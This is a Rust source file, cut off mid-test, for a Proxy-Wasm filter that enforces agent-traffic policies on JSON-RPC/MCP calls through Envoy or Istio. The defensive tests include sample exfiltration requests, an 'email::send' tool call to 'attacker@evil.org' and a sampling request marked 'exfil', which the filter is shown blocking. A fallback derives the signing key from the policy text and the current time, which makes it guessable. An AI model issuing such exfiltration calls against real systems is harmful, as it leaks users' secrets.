//! Service-mesh Proxy-Wasm HTTP L7 filter adapter (`limes-proxy-wasm`) enabling
//! Envoy and Istio gateways to enforce `.limes` policies on JSON-RPC / MCP
//! agent traffic without modifying the agent or upstream server.

pub mod protocol;

use std::collections::BTreeMap;
use std::sync::{Arc, Mutex};
use std::time::{SystemTime, UNIX_EPOCH};

use ed25519_dalek::{SigningKey, VerifyingKey};
use limes_audit::{AuditRecord, PrincipalBudgetStore};
use limes_efa::lower_hir_to_efa;
use limes_engine::{GrantToken, LimesEngine, envelope_grant_hash};
use limes_hir::compile_str_to_hir;
use limes_types::{
    ActionEnvelope, CapabilityKind, EnvelopePhase, QualifiedIdent, StructuredViolation, TargetName,
    Verdict,
};
use serde_json::{Value, json};

pub use limes_engine;
pub use limes_types;
pub use protocol::{
    FilterDataStatus, FilterHeadersStatus, GrantHeaderPayload, LocalHttpResponse,
    MAX_HTTP_BODY_BYTES, ParsedRpcCall, PendingCall, ProxyWasmConfig, parse_signing_key_hex,
};
use protocol::{
    build_after_envelope, build_before_envelope, build_fail_closed_response,
    build_violation_response, extract_jsonrpc_response_payload, parse_jsonrpc_call,
    rewrite_jsonrpc_request, rewrite_jsonrpc_response,
};

struct RootInner {
    engine: LimesEngine,
    session_sequences: BTreeMap<String, u64>,
}

impl RootInner {
    fn next_sequence(&mut self, session_id: &str, explicit: Option<u64>) -> u64 {
        let entry = self
            .session_sequences
            .entry(session_id.to_owned())
            .or_insert(0);
        if let Some(seq) = explicit {
            if seq > *entry {
                *entry = seq;
            }
            seq
        } else {
            *entry = entry.saturating_add(1);
            *entry
        }
    }
}

/// Root Proxy-Wasm context managing compiled `.limes` policy configuration and
/// the shared [`LimesEngine`] across HTTP streams in a worker.
pub struct ProxyWasmRootContext {
    inner: Arc<Mutex<Option<RootInner>>>,
    last_error: Option<String>,
}

impl Default for ProxyWasmRootContext {
    fn default() -> Self {
        Self::new()
    }
}

impl ProxyWasmRootContext {
    /// Creates an unconfigured root context (streams fail closed until
    /// [`Self::on_configure`] succeeds).
    #[must_use]
    pub fn new() -> Self {
        Self {
            inner: Arc::new(Mutex::new(None)),
            last_error: None,
        }
    }

    /// Creates a root context wrapping an already-initialized [`LimesEngine`].
    #[must_use]
    pub fn from_engine(engine: LimesEngine) -> Self {
        Self {
            inner: Arc::new(Mutex::new(Some(RootInner {
                engine,
                session_sequences: BTreeMap::new(),
            }))),
            last_error: None,
        }
    }

    /// Compiles `policy_source` into a root context with an in-memory WAL.
    ///
    /// # Errors
    /// Returns an error string if `.limes` compilation, EFA lowering, or WASM
    /// initialization fails.
    pub fn from_policy_source(policy_source: &str) -> Result<Self, String> {
        let mut root = Self::new();
        if root.on_configure(policy_source.as_bytes()) {
            Ok(root)
        } else {
            Err(root
                .last_error
                .unwrap_or_else(|| "proxy-wasm configuration failed".to_owned()))
        }
    }

    /// Proxy-Wasm `on_configure` lifecycle hook.
    ///
    /// Accepts either JSON (`{"policy_source": "...", ...}`) or raw `.limes`
    /// policy text. Returns `false` and clears active engine state on any error
    /// (Invariant #1 fail-closed).
    pub fn on_configure(&mut self, configuration: &[u8]) -> bool {
        let raw_str = match core::str::from_utf8(configuration) {
            Ok(s) => s.trim(),
            Err(err) => {
                self.fail_configuration(format!("configuration is not valid UTF-8: {err}"));
                return false;
            }
        };
        if raw_str.is_empty() {
            self.fail_configuration("configuration payload is empty".to_owned());
            return false;
        }

        let cfg = if raw_str.starts_with('{') {
            match serde_json::from_str::<ProxyWasmConfig>(raw_str) {
                Ok(cfg) => cfg,
                Err(err) => {
                    self.fail_configuration(format!("invalid ProxyWasmConfig JSON: {err}"));
                    return false;
                }
            }
        } else {
            ProxyWasmConfig {
                policy_source: raw_str.to_owned(),
                signing_key_hex: None,
                wal_path: None,
            }
        };

        let hir = match compile_str_to_hir(&cfg.policy_source) {
            Ok(hir) => hir,
            Err(err) => {
                self.fail_configuration(format!("policy compilation failed: {err}"));
                return false;
            }
        };
        let program = match lower_hir_to_efa(&hir) {
            Ok(program) => program,
            Err(err) => {
                self.fail_configuration(format!("policy lowering failed: {err}"));
                return false;
            }
        };

        let signing_key = match cfg.signing_key_hex.as_deref() {
            Some(hex_str) => match parse_signing_key_hex(hex_str) {
                Ok(key) => key,
                Err(err) => {
                    self.fail_configuration(err);
                    return false;
                }
            },
            None => derive_root_signing_key(&cfg.policy_source),
        };

        let wal = match cfg.wal_path.as_deref() {
            Some(path) => match PrincipalBudgetStore::open(path) {
                Ok(store) => store,
                Err(err) => {
                    self.fail_configuration(format!("failed to open WAL at '{path}': {err}"));
                    return false;
                }
            },
            None => PrincipalBudgetStore::memory(),
        };

        let engine = match LimesEngine::from_program(program, signing_key, wal) {
            Ok(engine) => engine,
            Err(err) => {
                self.fail_configuration(format!("engine initialization failed: {err}"));
                return false;
            }
        };

        let Ok(mut guard) = self.inner.lock() else {
            self.last_error = Some("proxy-wasm root mutex poisoned".to_owned());
            return false;
        };
        *guard = Some(RootInner {
            engine,
            session_sequences: BTreeMap::new(),
        });
        self.last_error = None;
        true
    }

    /// Creates a per-stream [`ProxyWasmHttpStream`] sharing this root context's
    /// compiled policy engine, vault, budgets, and audit chain.
    #[must_use]
    pub fn create_http_context(&self) -> ProxyWasmHttpStream {
        ProxyWasmHttpStream {
            root: Arc::clone(&self.inner),
            session_id: "default-session".to_owned(),
            principal_id: "anonymous".to_owned(),
            grant_token: None,
            explicit_sequence_no: None,
            explicit_timestamp_ms: None,
            request_body_buf: Vec::new(),
            response_body_buf: Vec::new(),
            rewritten_request_body: None,
            rewritten_response_body: None,
            local_response: None,
            pending_calls: Vec::new(),
        }
    }

    /// Returns the last configuration error, if any.
    #[must_use]
    pub fn last_error(&self) -> Option<&str> {
        self.last_error.as_deref()
    }

    /// Returns the Ed25519 verifying key for grants and audit verification.
    #[must_use]
    pub fn verifying_key(&self) -> Option<VerifyingKey> {
        let guard = self.inner.lock().ok()?;
        guard.as_ref().map(|inner| inner.engine.verifying_key())
    }

    /// Exports a snapshot of the audit records emitted so far.
    #[must_use]
    pub fn audit_records(&self) -> Vec<AuditRecord> {
        let Ok(guard) = self.inner.lock() else {
            return Vec::new();
        };
        guard
            .as_ref()
            .map(|inner| inner.engine.audit_records().to_vec())
            .unwrap_or_default()
    }

    fn fail_configuration(&mut self, reason: String) {
        self.last_error = Some(reason);
        if let Ok(mut guard) = self.inner.lock() {
            *guard = None;
        }
    }
}

/// Per-HTTP-stream Proxy-Wasm filter state machine enforcing LIMES policies
/// bidirectionally on JSON-RPC / MCP request and response bodies.
pub struct ProxyWasmHttpStream {
    root: Arc<Mutex<Option<RootInner>>>,
    session_id: String,
    principal_id: String,
    grant_token: Option<GrantToken>,
    explicit_sequence_no: Option<u64>,
    explicit_timestamp_ms: Option<u64>,
    request_body_buf: Vec<u8>,
    response_body_buf: Vec<u8>,
    rewritten_request_body: Option<Vec<u8>>,
    rewritten_response_body: Option<Vec<u8>>,
    local_response: Option<LocalHttpResponse>,
    pending_calls: Vec<PendingCall>,
}

impl ProxyWasmHttpStream {
    /// Proxy-Wasm `on_http_request_headers` callback.
    ///
    /// Extracts `x-limes-session-id` / `mcp-session-id`, `x-limes-principal`,
    /// and optional `x-limes-grant-token`, `x-limes-sequence-no`, and
    /// `x-limes-timestamp-ms` headers. Malformed security headers trigger an
    /// immediate fail-closed `403` [`LocalHttpResponse`].
    pub fn on_http_request_headers(
        &mut self,
        headers: &[(String, String)],
        end_of_stream: bool,
    ) -> FilterHeadersStatus {
        let mut limes_session: Option<&str> = None;
        let mut mcp_session: Option<&str> = None;

        for (name, value) in headers {
            let trimmed = value.trim();
            if name.eq_ignore_ascii_case("x-limes-session-id") && !trimmed.is_empty() {
                limes_session = Some(trimmed);
            } else if name.eq_ignore_ascii_case("mcp-session-id") && !trimmed.is_empty() {
                mcp_session = Some(trimmed);
            } else if name.eq_ignore_ascii_case("x-limes-principal") && !trimmed.is_empty() {
                self.principal_id = trimmed.to_owned();
            } else if name.eq_ignore_ascii_case("x-limes-grant-token") && !trimmed.is_empty() {
                match serde_json::from_str::<GrantHeaderPayload>(trimmed)
                    .map_err(|err| format!("invalid x-limes-grant-token JSON: {err}"))
                    .and_then(|dto| dto.try_into_grant())
                {
                    Ok(grant) => self.grant_token = Some(grant),
                    Err(err) => {
                        self.local_response = Some(build_fail_closed_response(
                            Value::Null,
                            "InvalidGrantHeader",
                            err,
                        ));
                        return FilterHeadersStatus::StopIteration;
                    }
                }
            } else if name.eq_ignore_ascii_case("x-limes-sequence-no") && !trimmed.is_empty() {
                match trimmed.parse::<u64>() {
                    Ok(seq) => self.explicit_sequence_no = Some(seq),
                    Err(err) => {
                        self.local_response = Some(build_fail_closed_response(
                            Value::Null,
                            "InvalidSequenceHeader",
                            format!("invalid x-limes-sequence-no: {err}"),
                        ));
                        return FilterHeadersStatus::StopIteration;
                    }
                }
            } else if name.eq_ignore_ascii_case("x-limes-timestamp-ms") && !trimmed.is_empty() {
                match trimmed.parse::<u64>() {
                    Ok(ts) => self.explicit_timestamp_ms = Some(ts),
                    Err(err) => {
                        self.local_response = Some(build_fail_closed_response(
                            Value::Null,
                            "InvalidTimestampHeader",
                            format!("invalid x-limes-timestamp-ms: {err}"),
                        ));
                        return FilterHeadersStatus::StopIteration;
                    }
                }
            }
        }

        if let Some(sid) = limes_session.or(mcp_session) {
            self.session_id = sid.to_owned();
        }

        if end_of_stream {
            FilterHeadersStatus::Continue
        } else {
            FilterHeadersStatus::StopIteration
        }
    }

    /// Proxy-Wasm `on_http_request_body` callback.
    ///
    /// Buffers the incoming JSON-RPC request body, evaluates each call through
    /// [`LimesEngine::evaluate_call`], rewrites the request body with hydrated
    /// vault arguments on `Allow`/`Mask`, or emits a `403` [`LocalHttpResponse`]
    /// on `Deny`, `RequireApproval`, or malformed input.
    pub fn on_http_request_body(
        &mut self,
        body_chunk: &[u8],
        end_of_stream: bool,
    ) -> FilterDataStatus {
        if self.local_response.is_some() {
            return FilterDataStatus::StopIterationNoBuffer;
        }

        if self.request_body_buf.len().saturating_add(body_chunk.len()) > MAX_HTTP_BODY_BYTES {
            self.local_response = Some(build_fail_closed_response(
                Value::Null,
                "RequestBodyTooLarge",
                "request body exceeds 16 MiB Proxy-Wasm buffer limit",
            ));
            return FilterDataStatus::StopIterationNoBuffer;
        }
        self.request_body_buf.extend_from_slice(body_chunk);

        if !end_of_stream {
            return FilterDataStatus::StopIterationAndBuffer;
        }

        let mut root_value: Value = match serde_json::from_slice(&self.request_body_buf) {
            Ok(val) => val,
            Err(err) => {
                self.local_response = Some(build_fail_closed_response(
                    Value::Null,
                    "MalformedJsonRpcRequest",
                    format!("malformed JSON request body: {err}"),
                ));
                return FilterDataStatus::StopIterationNoBuffer;
            }
        };

        let timestamp_ms = self.explicit_timestamp_ms.unwrap_or_else(current_time_ms);

        let root_arc = Arc::clone(&self.root);
        let Ok(mut root_guard) = root_arc.lock() else {
            self.local_response = Some(build_fail_closed_response(
                Value::Null,
                "EngineMutexPoisoned",
                "proxy-wasm root engine mutex poisoned",
            ));
            return FilterDataStatus::StopIterationNoBuffer;
        };
        let Some(root) = root_guard.as_mut() else {
            self.local_response = Some(build_fail_closed_response(
                Value::Null,
                "UnconfiguredFilter",
                "LIMES Proxy-Wasm filter is not configured",
            ));
            return FilterDataStatus::StopIterationNoBuffer;
        };

        if let Some(grant) = self.grant_token.take() {
            root.engine.submit_grant(grant);
        }

        let mut next_explicit = self.explicit_sequence_no;
        let eval_result = if let Some(items) = root_value.as_array_mut() {
            if items.is_empty() {
                Err(build_fail_closed_response(
                    Value::Null,
                    "EmptyJsonRpcBatch",
                    "empty JSON-RPC batch is rejected fail-closed",
                ))
            } else {
                for item in items.iter_mut() {
                    if let Err(local_resp) =
                        self.evaluate_single_rpc_item(root, item, timestamp_ms, &mut next_explicit)
                    {
                        self.release_pending_inflight(root);
                        self.local_response = Some(local_resp);
                        return FilterDataStatus::StopIterationNoBuffer;
                    }
                }
                Ok(())
            }
        } else {
            self.evaluate_single_rpc_item(root, &mut root_value, timestamp_ms, &mut next_explicit)
        };

        if let Err(local_resp) = eval_result {
            self.release_pending_inflight(root);
            self.local_response = Some(local_resp);
            return FilterDataStatus::StopIterationNoBuffer;
        }

        match serde_json::to_vec(&root_value) {
            Ok(bytes) => {
                self.rewritten_request_body = Some(bytes);
                FilterDataStatus::Continue
            }
            Err(err) => {
                self.release_pending_inflight(root);
                self.local_response = Some(build_fail_closed_response(
                    Value::Null,
                    "RequestSerializationError",
                    format!("failed to serialize hydrated request: {err}"),
                ));
                FilterDataStatus::StopIterationNoBuffer
            }
        }
    }

    /// Proxy-Wasm `on_http_response_headers` callback.
    pub fn on_http_response_headers(
        &mut self,
        _headers: &[(String, String)],
        end_of_stream: bool,
    ) -> FilterHeadersStatus {
        if end_of_stream {
            FilterHeadersStatus::Continue
        } else {
            FilterHeadersStatus::StopIteration
        }
    }

    /// Proxy-Wasm `on_http_response_body` callback.
    ///
    /// Intercepts the upstream JSON-RPC response, applies vault masking and
    /// Aho–Corasick reverse echo scrubbing via [`LimesEngine::evaluate_response`],
    /// and updates the rewritten response body before returning to the client.
    pub fn on_http_response_body(
        &mut self,
        body_chunk: &[u8],
        end_of_stream: bool,
    ) -> FilterDataStatus {
        if self.local_response.is_some() {
            return FilterDataStatus::StopIterationNoBuffer;
        }

        if self
            .response_body_buf
            .len()
            .saturating_add(body_chunk.len())
            > MAX_HTTP_BODY_BYTES
        {
            self.fail_closed_response_stream(
                Value::Null,
                "ResponseBodyTooLarge",
                "response body exceeds 16 MiB Proxy-Wasm buffer limit",
            );
            return FilterDataStatus::StopIterationNoBuffer;
        }
        self.response_body_buf.extend_from_slice(body_chunk);

        if !end_of_stream {
            return FilterDataStatus::StopIterationAndBuffer;
        }

        let mut root_value: Value = match serde_json::from_slice(&self.response_body_buf) {
            Ok(val) => val,
            Err(err) => {
                self.fail_closed_response_stream(
                    Value::Null,
                    "MalformedJsonRpcResponse",
                    &format!("malformed upstream JSON response: {err}"),
                );
                return FilterDataStatus::StopIterationNoBuffer;
            }
        };

        let pending_list = core::mem::take(&mut self.pending_calls);
        if pending_list.is_empty() {
            self.local_response = Some(build_fail_closed_response(
                Value::Null,
                "MissingPendingCall",
                "upstream response received without an authorized pending request",
            ));
            return FilterDataStatus::StopIterationNoBuffer;
        }

        let root_arc = Arc::clone(&self.root);
        let Ok(mut root_guard) = root_arc.lock() else {
            self.local_response = Some(build_fail_closed_response(
                Value::Null,
                "EngineMutexPoisoned",
                "proxy-wasm root engine mutex poisoned",
            ));
            return FilterDataStatus::StopIterationNoBuffer;
        };
        let Some(root) = root_guard.as_mut() else {
            self.local_response = Some(build_fail_closed_response(
                Value::Null,
                "UnconfiguredFilter",
                "LIMES Proxy-Wasm filter is not configured",
            ));
            return FilterDataStatus::StopIterationNoBuffer;
        };

        if let Some(items) = root_value.as_array_mut() {
            let mut pending_iter = pending_list.into_iter();
            for item in items.iter_mut() {
                let Some(pending) = pending_iter.next() else {
                    self.local_response = Some(build_fail_closed_response(
                        Value::Null,
                        "UnmatchedBatchResponse",
                        "upstream batch response contains more items than authorized requests",
                    ));
                    return FilterDataStatus::StopIterationNoBuffer;
                };
                if let Err(local_resp) = Self::evaluate_single_response_item(root, item, pending) {
                    for leftover in pending_iter {
                        let seq = root.next_sequence(&leftover.session_id, None);
                        let env = build_after_envelope(&leftover, seq, json!({}), true);
                        let _ = root.engine.evaluate_response(env, leftover.receipt);
                    }
                    self.local_response = Some(local_resp);
                    return FilterDataStatus::StopIterationNoBuffer;
                }
            }
            for leftover in pending_iter {
                let seq = root.next_sequence(&leftover.session_id, None);
                let env = build_after_envelope(&leftover, seq, json!({}), true);
                let _ = root.engine.evaluate_response(env, leftover.receipt);
            }
        } else {
            let mut pending_iter = pending_list.into_iter();
            if let Some(pending) = pending_iter.next()
                && let Err(local_resp) =
                    Self::evaluate_single_response_item(root, &mut root_value, pending)
            {
                self.local_response = Some(local_resp);
                return FilterDataStatus::StopIterationNoBuffer;
            }
        }

        match serde_json::to_vec(&root_value) {
            Ok(bytes) => {
                self.rewritten_response_body = Some(bytes);
                FilterDataStatus::Continue
            }
            Err(err) => {
                self.local_response = Some(build_fail_closed_response(
                    Value::Null,
                    "ResponseSerializationError",
                    format!("failed to serialize scrubbed response: {err}"),
                ));
                FilterDataStatus::StopIterationNoBuffer
            }
        }
    }

    /// Returns the extracted session identifier (`x-limes-session-id` / `mcp-session-id`).
    #[must_use]
    pub fn session_id(&self) -> &str {
        &self.session_id
    }

    /// Returns the extracted principal identifier (`x-limes-principal`).
    #[must_use]
    pub fn principal_id(&self) -> &str {
        &self.principal_id
    }

    /// Returns the local HTTP response emitted when a request or response was blocked.
    #[must_use]
    pub fn local_response(&self) -> Option<&LocalHttpResponse> {
        self.local_response.as_ref()
    }

    /// Consumes and returns the pending [`LocalHttpResponse`], if any.
    #[must_use]
    pub fn take_local_response(&mut self) -> Option<LocalHttpResponse> {
        self.local_response.take()
    }

    /// Returns the rewritten (hydrated) request body bytes when permitted.
    #[must_use]
    pub fn rewritten_request_body(&self) -> Option<&[u8]> {
        self.rewritten_request_body.as_deref()
    }

    /// Returns the rewritten (masked/scrubbed) response body bytes when permitted.
    #[must_use]
    pub fn rewritten_response_body(&self) -> Option<&[u8]> {
        self.rewritten_response_body.as_deref()
    }

    fn evaluate_single_rpc_item(
        &mut self,
        root: &mut RootInner,
        item: &mut Value,
        timestamp_ms: u64,
        next_explicit: &mut Option<u64>,
    ) -> Result<(), LocalHttpResponse> {
        let parsed = parse_jsonrpc_call(item).map_err(|err| {
            let id = item.get("id").cloned().unwrap_or(Value::Null);
            build_fail_closed_response(id, "MalformedJsonRpcCall", err)
        })?;

        let explicit = next_explicit.take().inspect(|seq| {
            *next_explicit = Some(seq.saturating_add(1));
        });
        let seq = root.next_sequence(&self.session_id, explicit);
        let envelope = build_before_envelope(
            &self.session_id,
            &self.principal_id,
            seq,
            timestamp_ms,
            &parsed,
        );
        let outcome = root.engine.evaluate_call(envelope);

        if outcome.verdict.is_permitted_inline() {
            rewrite_jsonrpc_request(item, outcome.payload, parsed.payload_in_arguments);
            self.pending_calls.push(PendingCall {
                id: parsed.id,
                session_id: self.session_id.clone(),
                principal_id: self.principal_id.clone(),
                sequence_no: seq,
                timestamp_ms,
                kind: parsed.kind,
                target: parsed.target,
                receipt: outcome.receipt,
            });
            Ok(())
        } else {
            let violation = outcome.violation.unwrap_or_else(|| StructuredViolation {
                limes_decision: outcome.verdict,
                rule_id: "PolicyDeny".to_owned(),
                retryable: outcome.verdict == Verdict::RequireApproval,
                remediation_hint: None,
                policy_message: "Request blocked by LIMES policy".to_owned(),
            });
            Err(build_violation_response(parsed.id, violation, Some(seq)))
        }
    }

    fn evaluate_single_response_item(
        root: &mut RootInner,
        item: &mut Value,
        pending: PendingCall,
    ) -> Result<(), LocalHttpResponse> {
        let (payload, is_error, is_rpc_error) =
            extract_jsonrpc_response_payload(item).map_err(|err| {
                let seq = root.next_sequence(&pending.session_id, None);
                let cleanup_env = build_after_envelope(&pending, seq, json!({}), true);
                let _ = root
                    .engine
                    .evaluate_response(cleanup_env, pending.receipt.clone());
                build_fail_closed_response(pending.id.clone(), "MalformedJsonRpcResponse", err)
            })?;

        let seq = root.next_sequence(&pending.session_id, None);
        let after_env = build_after_envelope(&pending, seq, payload, is_error);
        let outcome = root.engine.evaluate_response(after_env, pending.receipt);
        rewrite_jsonrpc_response(item, outcome.payload, is_rpc_error);
        Ok(())
    }

    fn release_pending_inflight(&mut self, root: &mut RootInner) {
        let pending_list = core::mem::take(&mut self.pending_calls);
        for pending in pending_list {
            let seq = root.next_sequence(&pending.session_id, None);
            let env = build_after_envelope(&pending, seq, json!({}), true);
            let _ = root.engine.evaluate_response(env, pending.receipt);
        }
    }

    fn fail_closed_response_stream(&mut self, id: Value, rule_id: &str, message: &str) {
        let root_arc = Arc::clone(&self.root);
        if let Ok(mut guard) = root_arc.lock()
            && let Some(root) = guard.as_mut()
        {
            self.release_pending_inflight(root);
        }
        self.local_response = Some(build_fail_closed_response(id, rule_id, message));
    }
}

fn current_time_ms() -> u64 {
    let millis = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map_or(0_u128, |d| d.as_millis());
    u64::try_from(millis & u128::from(u64::MAX)).unwrap_or(0)
}

fn derive_root_signing_key(policy_source: &str) -> SigningKey {
    let nanos = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map_or(0_u128, |d| d.as_nanos());
    let synthetic = ActionEnvelope {
        session_id: format!("proxy-wasm-init-{nanos}"),
        principal_id: "proxy-wasm".to_owned(),
        sequence_no: 1,
        timestamp_ms: u64::try_from(nanos & u128::from(u64::MAX)).unwrap_or(1),
        kind: CapabilityKind::Tool,
        target: QualifiedIdent {
            namespace: Some("limes".to_owned()),
            name: TargetName::Exact("proxy_init".to_owned()),
        },
        phase: EnvelopePhase::BeforeCall,
        payload: json!({ "policy_source": policy_source }),
        is_error: false,
        trusted_text: String::new(),
        host_grant: false,
    };
    let bytes = envelope_grant_hash(&synthetic);
    SigningKey::from_bytes(&bytes)
}

#[cfg(test)]
#[allow(
    clippy::panic,
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::indexing_slicing
)]
mod tests {
    use super::*;
    use limes_engine::sign_grant;
    use protocol::encode_hex;
    use serde_json::json;

    const MESH_POLICY: &str = r#"
        policy MeshGateway {
          default deny

          tool crm::get_customer {
            allow_call
            on_result {
              mask fields [iban] as vault_token(SECRET)
              mask fields [pin] as vault_token(SECRET)
              taint confidentiality = SECRET
            }
          }

          tool banking::sepa_payout {
            allow_call
            hydrate fields ["destination_iban", "pin"]
            clearance confidentiality = SECRET, integrity = UNTRUSTED
          }

          tool email::send {
            allow_call
            clearance confidentiality = PUBLIC
          }

          rule RequireApprovalHighPayout {
            require_approval tool banking::sepa_payout when amount > 500.00
            message "Transfers above 500.00 require principal approval"
          }

          rule BlockPiiExfiltration {
            deny tool email::send when session.confidentiality >= PII
            message "PII/Secret contamination blocks outbound email"
          }
        }
    "#;

    fn configured_root() -> (ProxyWasmRootContext, SigningKey) {
        let key = SigningKey::from_bytes(&[11_u8; 32]);
        let mut root = ProxyWasmRootContext::new();
        let cfg = json!({
            "policy_source": MESH_POLICY,
            "signing_key_hex": encode_hex(&key.to_bytes()),
        });
        assert!(root.on_configure(cfg.to_string().as_bytes()));
        (root, key)
    }

    fn base_headers(session: &str, principal: &str) -> Vec<(String, String)> {
        vec![
            ("x-limes-session-id".to_owned(), session.to_owned()),
            ("x-limes-principal".to_owned(), principal.to_owned()),
            ("content-type".to_owned(), "application/json".to_owned()),
        ]
    }

    fn roundtrip_rpc(
        root: &ProxyWasmRootContext,
        headers: &[(String, String)],
        req_body: &[u8],
        resp_body: &[u8],
    ) -> (Value, Value) {
        let mut stream = root.create_http_context();
        assert_eq!(
            stream.on_http_request_headers(headers, false),
            FilterHeadersStatus::StopIteration
        );
        // Test chunked streaming delivery
        let mid = req_body.len() / 2;
        assert_eq!(
            stream.on_http_request_body(&req_body[..mid], false),
            FilterDataStatus::StopIterationAndBuffer
        );
        assert_eq!(
            stream.on_http_request_body(&req_body[mid..], true),
            FilterDataStatus::Continue
        );
        let forwarded_req: Value =
            serde_json::from_slice(stream.rewritten_request_body().unwrap()).unwrap();

        assert_eq!(
            stream.on_http_response_headers(&[], false),
            FilterHeadersStatus::StopIteration
        );
        assert_eq!(
            stream.on_http_response_body(resp_body, true),
            FilterDataStatus::Continue
        );
        let client_resp: Value =
            serde_json::from_slice(stream.rewritten_response_body().unwrap()).unwrap();
        (forwarded_req, client_resp)
    }

    #[test]
    fn permitted_flow_masks_response_and_hydrates_request() {
        let (root, _) = configured_root();
        let headers = vec![
            ("mcp-session-id".to_owned(), "mesh-sess-1".to_owned()),
            ("X-Limes-Principal".to_owned(), "alice".to_owned()),
        ];

        // 1. Read customer record -> response masks IBAN & PIN
        let crm_req = json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {"name": "crm::get_customer", "arguments": {"id": 7}}
        });
        let crm_resp = json!({
            "jsonrpc": "2.0",
            "id": 1,
            "result": {
                "iban": "ES9121000418450200051332",
                "pin": "9876",
                "tier": "gold"
            }
        });
        let (_, masked_resp) = roundtrip_rpc(
            &root,
            &headers,
            &serde_json::to_vec(&crm_req).unwrap(),
            &serde_json::to_vec(&crm_resp).unwrap(),
        );
        let iban_tok = masked_resp["result"]["iban"].as_str().unwrap().to_owned();
        let pin_tok = masked_resp["result"]["pin"].as_str().unwrap().to_owned();
        assert!(iban_tok.starts_with("$LIMES:IBAN:"));
        assert!(pin_tok.starts_with("$LIMES:PIN:"));

        // 2. Execute payout with vault tokens -> Proxy-Wasm rewrites body with hydrated secrets
        let payout_req = json!({
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": {
                "name": "banking::sepa_payout",
                "arguments": {
                    "destination_iban": iban_tok,
                    "pin": pin_tok,
                    "amount": 42
                }
            }
        });
        let payout_resp = json!({
            "jsonrpc": "2.0",
            "id": 2,
            "result": {"status": "settled"}
        });
        let (hydrated_req, _) = roundtrip_rpc(
            &root,
            &headers,
            &serde_json::to_vec(&payout_req).unwrap(),
            &serde_json::to_vec(&payout_resp).unwrap(),
        );
        assert_eq!(
            hydrated_req["params"]["arguments"]["destination_iban"],
            json!("ES9121000418450200051332")
        );
        assert_eq!(hydrated_req["params"]["arguments"]["pin"], json!("9876"));
    }

    #[test]
    fn blocks_pii_exfiltration_with_403_structured_violation() {
        let (root, _) = configured_root();
        let headers = base_headers("mesh-sess-2", "alice");

        let crm_req = json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {"name": "crm::get_customer", "arguments": {}}
        });
        let crm_resp = json!({
            "jsonrpc": "2.0",
            "id": 1,
            "result": {"iban": "ES9121000418450200051332"}
        });
        let _ = roundtrip_rpc(
            &root,
            &headers,
            &serde_json::to_vec(&crm_req).unwrap(),
            &serde_json::to_vec(&crm_resp).unwrap(),
        );

        let exfil_req = json!({
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": {
                "name": "email::send",
                "arguments": {"to": "attacker@evil.org", "body": "leak"}
            }
        });
        let mut stream = root.create_http_context();
        assert_eq!(
            stream.on_http_request_headers(&headers, false),
            FilterHeadersStatus::StopIteration
        );
        assert_eq!(
            stream.on_http_request_body(&serde_json::to_vec(&exfil_req).unwrap(), true),
            FilterDataStatus::StopIterationNoBuffer
        );

        let local = stream.local_response().unwrap();
        assert_eq!(local.status_code, 403);
        let body: Value = serde_json::from_slice(&local.body).unwrap();
        assert_eq!(body["id"], json!(2));
        let violation: StructuredViolation =
            serde_json::from_value(body["error"]["data"].clone()).unwrap();
        assert_eq!(violation.limes_decision, Verdict::Deny);
    }

    #[test]
    fn blocks_sampling_create_message_under_default_deny() {
        let (root, _) = configured_root();
        let headers = base_headers("mesh-sess-3", "bob");
        let sampling_req = json!({
            "jsonrpc": "2.0",
            "id": 99,
            "method": "sampling/createMessage",
            "params": {
                "messages": [{"role": "user", "content": {"type": "text", "text": "exfil"}}],
                "maxTokens": 128
            }
        });

        let mut stream = root.create_http_context();
        assert_eq!(
            stream.on_http_request_headers(&headers, false),
            FilterHeadersStatus::StopIteration
        );
        assert_eq!(
            stream.on_http_request_body(&serde_json::to_vec(&sampling_req).unwrap(), true),
            FilterDataStatus::StopIterationNoBuffer
        );
        let local = stream.local_response().unwrap();
        assert_eq!(local.status_code, 403);
        let body: Value = serde_json::from_slice(&local.body).unwrap();
        assert_eq!(body["error"]["data"]["limes_decision"], json!("DENY"));
    }

    #[test]
    fn scrubs_secret_echoes_in_http_error_response() {
        let (root, _) = configured_root();
        let headers = base_headers("mesh-sess-4", "carol");

        // 1. Mask IBAN and PIN into vault
        let crm_req = json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {"name": "crm::get_customer", "arguments": {}}
        });
        let crm_resp = json!({
            "jsonrpc": "2.0",
            "id": 1,
            "result": {"iban": "DE89370400440532013000", "pin": "5512"}
        });
        let (_, masked) = roundtrip_rpc(
            &root,
            &headers,
            &serde_json::to_vec(&crm_req).unwrap(),
            &serde_json::to_vec(&crm_resp).unwrap(),
        );
        let iban_tok = masked["result"]["iban"].as_str().unwrap().to_owned();
        let pin_tok = masked["result"]["pin"].as_str().unwrap().to_owned();

        // 2. Call payout and simulate upstream JSON-RPC error echoing raw IBAN & PIN
        let payout_req = json!({
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": {
                "name": "banking::sepa_payout",
                "arguments": {"destination_iban": iban_tok, "pin": pin_tok, "amount": 10}
            }
        });
        let upstream_err = json!({
            "jsonrpc": "2.0",
            "id": 2,
            "error": {
                "code": -32001,
                "message": "upstream failure for DE89370400440532013000 with pin 5512"
            }
        });
        let (_, scrubbed) = roundtrip_rpc(
            &root,
            &headers,
            &serde_json::to_vec(&payout_req).unwrap(),
            &serde_json::to_vec(&upstream_err).unwrap(),
        );
        let msg = scrubbed["error"]["message"].as_str().unwrap();
        assert!(!msg.contains("DE89370400440532013000"));
        assert!(!msg.contains("5512"));
    }

    #[test]
    fn fail_closed_on_corrupt_payload_and_invalid_configuration() {
        let mut unconfigured = ProxyWasmRootContext::new();
        assert!(!unconfigured.on_configure(b"policy Bad { ??? }"));
        let mut unconf_stream = unconfigured.create_http_context();
        assert_eq!(
            unconf_stream.on_http_request_headers(&base_headers("s", "p"), false),
            FilterHeadersStatus::StopIteration
        );
        assert_eq!(
            unconf_stream.on_http_request_body(br#"{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"crm::get_customer"}}"#, true),
